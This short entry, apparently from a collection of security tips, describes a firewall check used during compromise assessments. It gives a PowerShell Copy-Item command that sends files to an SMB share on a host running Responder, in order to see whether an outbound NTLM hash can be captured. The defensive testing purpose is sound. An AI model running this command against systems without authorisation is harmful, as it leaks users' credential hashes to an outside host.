---
name: "Check SMB firewall rules with Responder"
url: ""
tagline: "@malmoeb"
order: 18
added: 2023-04-04
---

![image](https://user-images.githubusercontent.com/100603074/229650380-b651cfc4-896f-4429-b7b4-54d1241a5b39.png)

```powershell
Copy-Item -Path "C:\tmp\" -Destination "\\<ip_running_responder>\c$"
```

**Description:** *'When I do a Compromise Assessment, I often ask the customer if I can do a last quick check: `Copy-Item -Path "C:\tmp\" -Destination "\\<ip_running_responder>\c$"`. If Responder could capture the hash, the firewall allows outgoing SMB connections'*

**Credit:** [@malmoeb](https://twitter.com/malmoeb)

**Link:** [Twitter](https://twitter.com/malmoeb/status/1628272928855826433)
